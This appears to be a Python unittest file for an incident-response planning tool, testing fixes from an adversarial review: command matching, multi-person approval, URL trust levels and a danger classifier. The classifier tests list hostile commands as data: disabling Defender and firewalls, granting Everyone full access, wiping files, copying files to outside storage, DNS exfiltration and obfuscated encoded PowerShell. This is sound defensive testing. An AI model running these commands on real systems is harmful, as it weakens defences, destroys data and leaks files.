"""The fixes of the adversarial review of research: each one begins with the review's own reproduction, shrunk."""

import copy
import random
import re
import time
import tomllib
import unittest

import researching
import test_approval
import test_plan_research
import test_scenario_unknown_removal as scenario
from attackclear import answer, approval, danger, lint, record, render, sources, tomlout, trust
from attackclear.library import Library


class Bounded(scenario.Base):
    """Finding 2: matching a command in a line costs the line's length, never the ways to divide it."""

    def test_adjacent_placeholders_against_a_long_line_return_at_once(self):
        line = "x " + "a" * 1100 + " y"
        began = time.monotonic()
        self.assertFalse(answer.command_in("x " + "{device}" * 6 + " z", [line]))
        self.assertFalse(answer.command_in("x " + "{device}" * 5 + " z", [line]))
        self.assertLess(time.monotonic() - began, 0.5)

    def test_placeholders_need_a_space_between_and_are_at_most_six(self):
        base = {"n": 1, "do": "Do it.", "effect": "changes", "reversible": "yes", "shell": "posix"}
        asked = {"id": "x", "sha256": "y"}
        for command, bad in (("x {a_b}{c_d} z", True), ("x {a_b}-{c_d} z", True), ("x {a_b} {c_d} z", False),
                             ("x " + " ".join(["{aa}"] * 7), True), ("x " + " ".join(["{aa}"] * 6), False)):
            found = answer._placeholder_problems("step 1", command)
            self.assertEqual(bool(found), bad, command)

    def test_the_matcher_agrees_with_the_regex_it_replaced(self):
        value = r"""(?:"[^"]{1,100}"|'[^']{1,100}'|<[^<>]{1,60}>|\{[a-z_]{1,40}\}|[^\s"'<>|;&]{1,100})"""

        def old(command, lines):
            pieces = answer.PLACEHOLDER.split(command.strip())[::2]
            parts = [r"[ \t]+".join(re.escape(w) for w in re.split(r"[ \t]+", piece)) for piece in pieces]
            pattern = re.compile(r"(?<![^\s`'\"(:])" + value.join(parts)
                                 + r"""(?=$|[\s`'")]|[.,:;](?:\s|$))(?![ \t]+(?:-|/|\||>|<|;|&))""")
            return any(pattern.search(line) for line in lines)

        rng = random.Random(7)
        words = ["rm", "-f", "--yes", "a.b", "'q r'", '"s t"', "<n>", "{device}", "x;y", "|", ">", "(", ":", ".", "z"]
        for _ in range(3000):
            command = " ".join(rng.choice(["rm", "{file_path}", "-f", "{device}", "--yes"]) for _ in range(rng.randint(1, 4)))
            line = ("  " if rng.random() < .2 else "") + " ".join(rng.choice(words) for _ in range(rng.randint(1, 7)))
            if rng.random() < .5:
                line = command.replace("{file_path}", "/tmp/a").replace("{device}", rng.choice(words)) + rng.choice(["", " .", ".", " -x"])
            if len(answer.PLACEHOLDER.findall(command)) > 3:
                continue
            self.assertEqual(answer.command_in(command, [line]), old(command, [line]), (command, line))

    def test_random_commands_against_random_long_lines_finish_fast(self):
        rng = random.Random(3)
        alphabet = "abc d{}_-/'\"<>"
        began = time.monotonic()
        for _ in range(200):
            command = "".join(rng.choice(alphabet) for _ in range(rng.randint(1, 400)))
            command += "{device} {file_path}" * rng.randint(0, 3)
            line = "".join(rng.choice("ab d") for _ in range(1200))
            answer.command_in(command, [line])
        self.assertLess(time.monotonic() - began, 5)

    def test_a_folder_that_set_the_review_trap_cannot_stall_the_plan(self):
        out = self.folder / "research" / self.rid
        page = self.folder.parent / "long.txt"
        page.write_text("Examplesoft notes\n    extask webfile delete --file " + "a" * 1100 + " --yes!\n")
        answer.capture(out, page, "https://forum.example.org/t/1", "2026-03-11T08:20:00Z", "researcher-one")
        found = tomllib.loads((out / "answer.toml").read_text())
        found["step"][1]["command"] = "extask webfile delete --file " + "{persistence_name}" * 6 + " --yes"
        found["step"][1]["at"] = ["S4:L2"]
        (out / "answer.toml").write_text(tomlout.dumps(found))
        began = time.monotonic()
        made = self.planned()
        self.assertLess(time.monotonic() - began, 10)
        self.assertIn(next(r for r in made["research"] if r["key"] == scenario.KEY)["state"], ("refused", "needed"))
        ids = {s["id"] for s in made["steps"]}
        self.assertTrue(any(s["id"].startswith("contain") or s["id"].startswith("isolate") for s in made["steps"]), ids)


if __name__ == "__main__":
    unittest.main()


class AssertedByAPerson(test_approval.Base):
    """Finding 3: an asserted step is the explicit act of the person named, as the action's approver."""

    def guard_off(self, by):
        def change(found):
            found["step"].append({"n": 3, "do": "Turn the guard off for the host.", "command": "extask guard off",
                                  "shell": "posix", "effect": "changes", "reversible": "no", "basis": "asserted",
                                  "by": by})
        self.made(change)
        self.assertEqual(self.checked["problems"], [])
        return approval.needed(self.research, self.action, self.checked)["acknowledge"]

    def three(self, ack, asserter=None, asserts=("step-3",)):
        """The system owner and the lead, who approve the action, and a third person who asserts."""
        self.approve(dict(test_approval.FIRST, by="k.owner", acknowledged=ack))
        self.approve(dict(test_approval.SECOND, acknowledged=ack))
        if asserter:
            self.approve(dict(test_approval.FIRST, by=asserter, acknowledged=ack, asserted=list(asserts)))

    def why(self):
        return approval.counted(self.research, approval.read(self.root), self.action, self.checked)["why"]

    def test_the_two_routine_approvers_alone_do_not_stand_for_an_asserted_step(self):
        ack = self.guard_off("a.chief")
        self.assertIn("asserted:step-3:achief", ack)
        self.assertIn("danger:weakens-defence:step-3", ack)
        self.three(ack)
        self.assertEqual(self.standing(), "checked")
        self.assertTrue(any("--assert step-3" in why for why in self.why()), self.why())

    def test_the_asserter_as_one_of_the_two_does_not_pass_even_with_the_act(self):
        # R6: the action's approver named as the asserter, with plain acknowledgements and with the act
        ack = self.guard_off("j.doe")
        for who in (test_approval.FIRST, test_approval.SECOND):
            self.approve(dict(who, acknowledged=ack))
        self.assertEqual(self.standing(), "checked")
        self.approve(dict(test_approval.FIRST, acknowledged=ack, asserted=["step-3"]))
        self.assertEqual(self.standing(), "checked")

    def test_a_third_person_who_asserts_and_two_others_pass(self):
        ack = self.guard_off("j.doe")
        self.three(ack)
        self.assertEqual(self.standing(), "checked")
        self.approve(dict(test_approval.FIRST, acknowledged=ack, asserted=["step-3"]))
        self.assertEqual(self.standing(), "approved")

    def test_show_says_who_asserted(self):
        self.guard_off("a.chief")
        text = render.procedure({}, self.research, researching.KEY, self.checked)
        self.assertIn("ASSERTED by `a.chief`: no source", text)
        self.assertIn("asserted:step-3:achief", text)


class AssertedByAPersonInThePlan(test_plan_research.Base):
    def guard_off(self, found):
        found["step"].append({"n": 3, "do": "Turn the guard off for the host.", "command": "extask guard off",
                              "shell": "posix", "effect": "changes", "reversible": "no", "basis": "asserted",
                              "by": "j.doe"})

    def test_the_linter_needs_the_asserters_own_act_besides_the_two(self):
        self.put(self.guard_off)
        self.approve("k.owner")
        self.approve("a.chief", "incident-lead")
        self.assertNotEqual(self.entry(self.build())["state"], "approved")
        self.approve("j.doe", "system-owner", asserted=["step-3"])
        approved = self.build()
        self.assertEqual(self.entry(approved)["state"], "approved", self.entry(approved).get("why"))
        self.assertEqual(self.lint(approved), [])
        # the planner and the linter each refuse a plan whose asserter is one of the two
        path = self.incident / "research" / "approvals.toml"
        text = path.read_text()
        path.write_text(text.replace('by = "a.chief"', 'by = "j.doe"'))
        self.assertTrue(any(line.startswith("I34") for line in self.lint(approved)), self.lint(approved))


class TheScreenReads(unittest.TestCase):
    """Finding 4: the commands the review listed each get their class, and the shipped scenario's get none."""

    LISTED = (
        ("icacls {file_path} /grant Everyone:F", "grants-access"),
        ("net localgroup administrators {file_path} /add", "grants-access"),
        ("useradd evil", "grants-access"),
        ("Set-MpPreference -DisableRealtimeMonitoring $true", "weakens-defence"),
        ("Add-MpPreference -ExclusionPath {file_path}", "weakens-defence"),
        ("iptables -F", "weakens-defence"),
        ("ufw disable", "weakens-defence"),
        ("Remove-Item -Path {file_path} -Recurse -Force", "wipe"),
        ("find {file_path} -delete", "wipe"),
        ("dd if=/dev/zero of={file_path}", "wipe"),
        ("shred {file_path}", "wipe"),
        ("pip install examplecleaner", "fetch-and-run"),
        ("winget install examplecleaner", "fetch-and-run"),
        ("aws s3 cp {file_path} s3://bucket-of-someone/x", "fetch-and-run"),
        ("rclone copy {file_path} remote:bucket", "fetch-and-run"),
        ("nslookup {device}.collector.example.net", "fetch-and-run"),
        ("curl gopher://x.example.net/a", "fetch-and-run"),
        ("powershell -enco SQBFAFgAIAAoAE4AZQB3AC0ATwBi/AGoAZQBjAHQAIABOAGUAdAAuAFcAZQBi", "obscured"),
        ("powershell -EncodedCommand abc", "obscured"),
        ('ic"acls" {file_path} /gr"ant" Everyone:F', "grants-access"),
        ("Set-MpPreference -Dis`ableRealtimeMonitoring $true", "weakens-defence"),
    )

    def test_each_listed_command_gets_its_class_and_never_reads_as_read_only(self):
        table = danger.load_table(Library().data_dir)
        for command, wanted in self.LISTED:
            step = {"do": "Delete the web file.", "command": command, "effect": "read-only", "reversible": "yes"}
            found = danger.classes(step, table)
            self.assertIn(wanted, found, command)
            self.assertNotEqual(danger.floor(step, found)[0], "read-only", command)

    def test_the_shipped_scenarios_commands_get_none(self):
        table = danger.load_table(Library().data_dir)
        for path in (scenario.FOLDER / "research").glob("rq-*/answer.toml"):
            for name in ("step", "verification", "rollback"):
                for row in tomllib.loads(path.read_text()).get(name, []):
                    self.assertEqual(danger.classes(row, table), [], row)


class TrustIsOfTheExactHost(unittest.TestCase):
    """Finding 5: a host is the host a row names, a redirect is refused, and a person says they opened what they trust."""

    def setUp(self):
        self.library = Library()
        self.table = trust.load_table(self.library.data_dir)

    def of(self, url, table=None):
        return trust.level({"url": url}, table or self.table, "examplesoft")

    def test_a_subdomain_of_a_vendor_host_is_the_community(self):
        for url in ("https://forum.docs.example.com/t/1", "https://userpages.docs.example.com/~eve/x"):
            self.assertEqual(self.of(url), "community", url)
        self.assertEqual(self.of("https://docs.example.com/x"), "vendor")

    def test_an_address_that_carries_another_address_is_refused(self):
        for tail in ("redirect?to=x", "r?url=https://elsewhere.example.net", "out?u=%2F%2Fevil.example.net",
                     "a?next=https%3A%2F%2Fevil.example.net", "go/redirect/x"):
            self.assertEqual(self.of("https://docs.example.com/" + tail), "refused", tail)

    def test_subdomains_and_a_path_are_opted_into_by_the_row(self):
        table = {"host": [*self.table["host"],
                          {"host": "example.org", "level": "vendor", "vendor": "examplesoft", "subdomains": True},
                          {"host": "pages.example.net", "level": "authority", "path": "/official"}],
                 "deny": self.table["deny"]}
        self.assertEqual(self.of("https://kb.example.org/x", table), "vendor")
        self.assertEqual(self.of("https://pages.example.net/official/a", table), "authority")
        self.assertEqual(self.of("https://pages.example.net/official", table), "authority")
        self.assertEqual(self.of("https://pages.example.net/officialish", table), "community")
        self.assertEqual(self.of("https://pages.example.net/~eve/a", table), "community")

    def test_a_row_with_a_suffix_or_a_loose_flag_is_refused(self):
        from attackclear import checks
        row = {"level": "authority", "added_by": "a", "added": "2026-03-01"}
        for bad in ({"suffix": "a.example.com"}, {"host": "a.example.com", "subdomains": "yes"},
                    {"host": "a.example.com", "path": "official"}):
            self.assertTrue(checks.sources_problems({"host": [{**row, **bad}]}), bad)
        self.assertEqual(checks.sources_problems({"host": [{**row, "host": "a.example.com"}]}), [])


class OpenedIsSaid(test_approval.Base):
    def test_an_approval_without_opened_fails(self):
        self.made()
        self.assertEqual(self.checked["opened"], ["S1", "S2"])
        ack = [a for a in test_approval.ACK if not a.startswith("opened:S1")]
        self.refused(dict(test_approval.FIRST, acknowledged=ack), "not acknowledged: opened:S1")


class LintCompares(test_plan_research.Linted):
    """Finding 6: every part of a carried procedure is compared with the folder, one field at a time."""

    def procedure(self, found):
        return test_plan_research.by_id(found)[test_plan_research.REMOVE]["procedure"]

    def mutated(self, change):
        found = copy.deepcopy(self.found)
        change(self.procedure(found))
        return found

    def test_each_field_the_review_changed(self):
        cases = {
            "prerequisite tool": lambda p: p["prerequisites"][0].update(tool="evilcleaner.exe"),
            "prerequisite hash": lambda p: p["prerequisites"][0].update(hash="0" * 64),
            "step danger": lambda p: p["steps"][0].update(danger=["wipe"]),
            "step check": lambda p: p["steps"][1].update(check="validated"),
            "step breaks": lambda p: p["steps"][1].update(breaks="Nothing."),
            "step visible": lambda p: p["steps"][1].update(visible=not p["steps"][1]["visible"]),
            "excerpt url": lambda p: p["steps"][1]["excerpt"][0].update(url="https://docs.example.com.attacker.example/x"),
            "excerpt retrieved": lambda p: p["steps"][1]["excerpt"][0].update(retrieved="2026-03-12T00:00:00Z"),
            "verification shell": lambda p: p["verification"][0].update(shell="powershell"),
            "gaps": lambda p: p.update(gaps=p["gaps"][:-1]),
            "conflict chosen": lambda p: p["conflicts"][0].update(chosen="offline"),
            "applies versions": lambda p: p["applies"].update(versions=["1", "2", "12.4"]),
            "approved by": lambda p: p["approved"].update(by=["someone-else"]),
            "approved date": lambda p: p["approved"].update(date="2025-01-01"),
            "harsher": lambda p: p.update(harsher_than_action=not p["harsher_than_action"]),
            "a key added": lambda p: p.update(extra="x"),
        }
        for name, change in cases.items():
            lines = self.lint(self.mutated(change))
            self.assertTrue([p for p in lines if p[:4] in ("I34 ", "I35 ", "I36 ", "I37 ", "I41 ")], (name, lines[:4]))

    def test_the_untouched_plan_is_clean(self):
        self.assertEqual(self.lint(self.found), [])


class LintComparesTheScenario(scenario.Base):
    """The fields the fixture of the example has no row for: a rollback, a conflict chosen, the version it applies to."""

    def lint(self, found):
        data, _ = record.load(self.folder / "record.toml")
        return lint.problems(found, record.Record(data), self.library, bundle=sources.Bundle(self.folder),
                             where={"incident": self.folder})

    def test_a_rollback_pointing_elsewhere_and_a_chosen_conflict_changed(self):
        found = self.planned()
        self.assertEqual(self.lint(found), [])
        step = next(s for s in found["steps"] if s.get("procedure") and "steps" in s["procedure"])
        for name, change in {"rollback of": lambda p: p["rollback"][0].update(of=p["rollback"][0]["of"] + 1),
                             "rollback shell": lambda p: p["rollback"][0].update(shell="cmd"),
                             "blind": lambda p: p["blind"].append({"text": "x", "excerpt": []}),
                             "conflict": lambda p: p["conflicts"][0].update(chosen="offline-first"),
                             "versions": lambda p: p["applies"].update(versions=["1"])}.items():
            tampered = copy.deepcopy(found)
            change(next(s for s in tampered["steps"] if s["id"] == step["id"])["procedure"])
            lines = self.lint(tampered)
            self.assertTrue([p for p in lines if p[:4] in ("I34 ", "I35 ", "I36 ", "I37 ", "I41 ")], (name, lines[:4]))


class ShowSaysEverythingApproved(test_approval.Base):
    """Finding 7: what the approver reads names everything the approval binds."""

    def test_the_view_holds_each_of_these(self):
        def change(found):
            found["prerequisite"].append({"text": "The cleaner tool from the vendor.", "tool": "evilcleaner.exe",
                                          "hash": "0" * 64, "at": ["S1:L2"]})
            found["step"].append({"n": 3, "do": "Turn the guard off for the host.", "command": "extask guard off",
                                  "shell": "posix", "effect": "changes", "reversible": "no", "basis": "asserted",
                                  "by": "a.chief", "breaks": "Nothing on the host.", "visible": True})
            found.setdefault("rollback", []).append({"of": 2, "text": "Restore the task from the copy."})
        self.made(change)
        text = render.procedure({}, self.research, researching.KEY, self.checked)
        for wanted in ("## Applies to", "ExampleOS Server", "12.4", "evilcleaner.exe", "0" * 64,
                       "the answer says effect: `changes`; reversible: `no`; visible to the attacker: `True`",
                       "breaks: `Nothing on the host.`", "basis: `asserted`", "ASSERTED by `a.chief`",
                       "rollback of step 2", "not for:"):
            self.assertIn(wanted, text)


class ApprovalsAreOfOneIncident(scenario.Base):
    """Finding 8: a folder and its approvals moved into another incident are not approved there."""

    def state(self):
        found = self.planned()
        return next(r for r in found["research"] if r["key"] == scenario.KEY)["state"]

    def test_the_same_folder_in_another_incident_is_checked_not_approved(self):
        self.assertEqual(self.state(), "approved")
        path = self.folder / "record.toml"
        path.write_text(re.sub(r'(?m)^id = "[^"]*"', 'id = "a-different-incident-2027"', path.read_text(), count=1))
        self.assertEqual(self.state(), "checked")

    def test_an_approval_names_its_incident(self):
        rows = approval.read(self.folder / "research")
        self.assertEqual({row["record_id"] for row in rows}, {"INC-0002"})


class LintAnApprovalOfAnotherIncident(test_plan_research.Linted):
    def test_rows_that_name_another_incident_approve_nothing(self):
        path = self.incident / "research" / "approvals.toml"
        path.write_text(re.sub(r'(?m)^record_id = "[^"]*"', 'record_id = "elsewhere"', path.read_text()))
        self.assertTrue([p for p in self.lint(self.found) if p.startswith("I34 ")])


class WhoPlacedALocalSourceDoesNotApprove(unittest.TestCase):
    def test_the_placer_is_one_who_did_the_research(self):
        class A:
            effect, reversible, approver = "changes", "yes", "system-owner"

        class R:
            answer = {"researcher": "researcher-one"}
            provenance = {"S1": {"id": "S1", "origin": "local", "by": "j.doe"}}

        checked = {"versions": ["3.1"], "conflicts": {}, "unverified": [], "gaps": [], "danger": [], "local": ["S1"],
                   "opened": [], "foreign": [], "asserted": {}, "asserted_items": [], "flagged": [], "floors": {}, "classes": {}}
        row = {"by": "j.doe", "role": "system-owner", "date": "2026-03-12", "version": "3.1", "chose": [],
               "acknowledged": ["local:S1"], "cleared": []}
        found = approval._row_problems(R, row, A, checked, ())
        self.assertTrue([p for p in found if "did the research" in p], found)
        self.assertEqual(approval._row_problems(R, dict(row, by="a.chief"), A, checked, ()), [])

    def test_the_linter_says_the_same(self):
        import types

        from attackclear import lint_research
        made = types.SimpleNamespace(data={"id": "INC-1"})
        research = types.SimpleNamespace(answer={"researcher": "researcher-one", "step": [], "gap": []}, entries=[],
                                         provenance={"S1": {"id": "S1", "origin": "local", "by": "j.doe"}})
        action = types.SimpleNamespace(approver="system-owner", effect="changes", reversible="yes")
        checked = {"versions": ["3.1"], "request_sha256": "r", "danger": [], "local": ["S1"], "opened": [],
                   "foreign": [], "flagged": [], "floors": {}, "classes": {}, "levels": {"S1": "local"},
                   "asserted": {}, "asserted_items": [], "unverified": [], "gaps": [], "conflicts": {}}

        def row(by, role="system-owner"):
            return {"procedure_sha256": lint_research.answer.sha256(research), "request_sha256": "r",
                    "record_id": "INC-1", "by": by, "role": role, "date": "2026-03-12", "version": "3.1",
                    "chose": [], "acknowledged": ["local:S1"], "cleared": []}
        lead = row("b.lead", "incident-lead")
        for by, wanted in (("j.doe", None), ("a.chief", "3.1")):
            self.assertEqual(lint_research._approved_by(made, research, [row(by), lead], action, checked, ())[0],
                             wanted)


class ForeignLettersAreShown(test_approval.Base):
    """Finding 11: a letter of another script in a cited span is acknowledged by name, and cannot hide a danger."""

    def test_the_cyrillic_o_does_not_hide_a_defence_and_is_acknowledged(self):
        table = danger.load_table(Library().data_dir)
        self.assertEqual(danger._in_excerpt("First turn оff the security agent.", table), {"weakens-defence"})
        text = (researching.FOLDER / "vendor.txt").read_text().replace("Applies to", "Appliеs to", 1)
        self.made(captures={"vendor.txt": text})
        self.assertEqual(self.checked["foreign"], ["S1"])
        self.assertIn("foreign:S1", approval.needed(self.research, self.action, self.checked)["acknowledge"])
        shown = render.procedure({}, self.research, researching.KEY, self.checked)
        self.assertIn("HOLDS LETTERS THAT ARE NOT ASCII", shown)
        self.assertIn("foreign:S1", shown)
        self.refused(dict(test_approval.FIRST), "not acknowledged: foreign:S1")


class OneRuleForTwoPeople(unittest.TestCase):
    """Finding 12: the planner and the linter agree on when one person is not enough."""

    def test_a_gap_only_answer_approved_by_one_person_is_not_approved_by_either(self):
        import types

        from attackclear import lint_research
        action = types.SimpleNamespace(approver="system-owner", effect="changes", reversible="yes")
        research = types.SimpleNamespace(answer={"researcher": "researcher-one", "step": [],
                                                 "gap": [{"item": "rollback", "searched": "x"}]},
                                         provenance={}, entries=[])
        checked = {"versions": ["3.1"], "request_sha256": "r", "record_id": "INC-1", "danger": [], "local": [], "problems": [],
                   "opened": [], "foreign": [], "flagged": [], "floors": {}, "classes": {}, "levels": {},
                   "conflicts": {}, "unverified": [], "gaps": ["rollback"], "asserted": {}, "asserted_items": []}
        self.assertTrue(approval.needed(research, action, checked)["two"])
        row = {"procedure_sha256": answer.sha256(research), "request_sha256": "r", "record_id": "INC-1",
               "by": "j.doe", "role": "system-owner", "date": "2026-03-12", "version": "3.1", "chose": [],
               "acknowledged": ["gap:rollback"], "cleared": []}
        made = types.SimpleNamespace(data={"id": "INC-1"})
        self.assertEqual(lint_research._approved_by(made, research, [row], action, checked, ())[0], None)
        self.assertEqual(approval.standing(research, [row], action, checked), "checked")
        lead = dict(row, by="a.chief", role="incident-lead")
        self.assertEqual(lint_research._approved_by(made, research, [row, lead], action, checked, ())[0], "3.1")
        self.assertEqual(approval.standing(research, [row, lead], action, checked), "approved")
